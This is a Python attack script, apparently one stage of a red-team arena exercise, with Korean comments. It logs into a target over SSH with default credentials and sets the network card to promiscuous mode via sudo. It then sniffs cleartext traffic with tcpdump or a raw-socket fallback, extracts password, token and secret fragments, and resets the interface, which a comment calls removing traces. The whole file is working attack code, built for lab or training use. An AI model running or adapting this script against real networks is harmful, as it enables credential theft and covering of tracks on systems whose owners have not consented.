"""Path N1 — Promiscuous Mode 네트워크 스니핑.

ubuntu-arena 에서 NIC 를 promiscuous mode 로 전환하고
arena-net(10.66.10.0/24) 의 평문 트래픽에서 자격증명을 추출한다.
"""

import os
import time

import paramiko

from lib.event_bus import publish

CAMPAIGN = os.environ.get("CAMPAIGN_ID", "unknown")
ROUND = int(os.environ.get("ROUND_NUM", "0"))
MODE = os.environ.get("ATTEMPT_MODE", "attack")
TARGET = os.environ.get("TARGET_HOST", "10.66.10.20")

SNIFF_SECONDS = 10


def main() -> None:
    ctx = {"campaign": CAMPAIGN, "round": ROUND, "mode": MODE, "path": "N1"}
    publish("red.attempt.started", {**ctx, "target": TARGET, "technique": "promiscuous_sniff"})

    ssh = paramiko.SSHClient()
    ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())

    try:
        ssh.connect(TARGET, username="deploy", password="deploy", timeout=10)
    except Exception as e:
        print(f"[N1] SSH failed: {e}")
        publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "ssh_failed"})
        return

    publish("red.foothold", {**ctx, "access": "ssh", "user": "deploy"})

    # 1. NIC 이름 확인
    _, stdout, _ = ssh.exec_command("ip -o link show | awk -F': ' '{print $2}' | grep -v lo | head -1")
    nic = stdout.read().decode().strip()
    if not nic:
        print("[N1] No NIC found")
        publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "no_nic"})
        ssh.close()
        return

    print(f"[N1] Target NIC: {nic}")

    # 2. promiscuous mode 전환
    _, stdout, stderr = ssh.exec_command(f"sudo ip link set {nic} promisc on 2>&1")
    promisc_result = stdout.read().decode().strip()
    err = stderr.read().decode().strip()
    if err:
        print(f"[N1] Promisc mode failed: {err}")
        publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "promisc_denied"})
        ssh.close()
        return

    # 현재 모드 확인
    _, stdout, _ = ssh.exec_command(f"ip link show {nic}")
    link_info = stdout.read().decode()
    is_promisc = "PROMISC" in link_info
    print(f"[N1] Promisc mode: {'ON' if is_promisc else 'OFF'}")

    if not is_promisc:
        publish("red.done", {**ctx, "verdict": "BLOCKED", "reason": "promisc_not_active"})
        ssh.close()
        return

    # 3. tcpdump 으로 패킷 캐처
    print(f"[N1] Capturing packets for {SNIFF_SECONDS}s...")
    cap_cmd = (
        f"timeout {SNIFF_SECONDS} tcpdump -i {nic} -c 200 -nn -A "
        f"'tcp port 80 or tcp port 5000 or tcp port 9090 or tcp port 6379' "
        f"2>/dev/null | head -500"
    )
    _, stdout, _ = ssh.exec_command(cap_cmd, timeout=SNIFF_SECONDS + 5)
    captured = stdout.read().decode()

    if not captured:
        # tcpdump 없으면 Python raw socket fallback
        print("[N1] tcpdump unavailable, trying Python raw socket...")
        py_sniff = (
            "python3 -c \""
            "import socket,struct,time;"
            "s=socket.socket(socket.AF_PACKET,socket.SOCK_RAW,socket.ntohs(3));"
            f"s.settimeout({SNIFF_SECONDS});"
            "pkts=[];"
            "start=time.time();"
            f"while time.time()-start<{SNIFF_SECONDS}:"
            " try:"
            "  d=s.recvfrom(65535)[0];"
            "  pkts.append(d);"
            " except: break;"
            "print(f'Captured {{len(pkts)}} packets');"
            "for p in pkts:"
            " try:"
            "  t=p[54:].decode('utf-8','ignore');"
            "  if any(k in t.lower() for k in ['password','token','auth','key','secret','redis']):"
            "   print('CRED_FOUND:',t[:200]);"
            " except: pass"
            "\" 2>/dev/null"
        )
        _, stdout, _ = ssh.exec_command(py_sniff, timeout=SNIFF_SECONDS + 5)
        captured = stdout.read().decode()

    # 4. 캐처 결과 분석
    cred_keywords = ["password", "token", "authorization", "auth", "key", "secret", "redis"]
    findings = []
    for line in captured.split("\n"):
        lower = line.lower()
        for kw in cred_keywords:
            if kw in lower:
                findings.append(line.strip()[:120])
                break

    unique_findings = list(set(findings))[:10]
    print(f"[N1] Packets captured: {len(captured.split(chr(10)))} lines")
    print(f"[N1] Credential-related findings: {len(unique_findings)}")
    for f in unique_findings:
        print(f"  → {f}")

    # 5. promiscuous mode 복원 (흔적 제거 시도)
    ssh.exec_command(f"sudo ip link set {nic} promisc off 2>/dev/null")

    ssh.close()

    if unique_findings:
        publish("red.objective", {
            **ctx,
            "objective": "credentials_sniffed",
            "findings": len(unique_findings),
            "technique": "promiscuous_mode",
        })
        publish("red.done", {**ctx, "verdict": "BREACH",
                             "detail": f"Sniffed {len(unique_findings)} credential fragments"})
    else:
        publish("red.objective", {
            **ctx,
            "objective": "traffic_captured",
            "technique": "promiscuous_mode",
        })
        publish("red.done", {**ctx, "verdict": "BREACH+DETECTED",
                             "detail": "Promisc mode active but no creds in cleartext"})


if __name__ == "__main__":
    main()
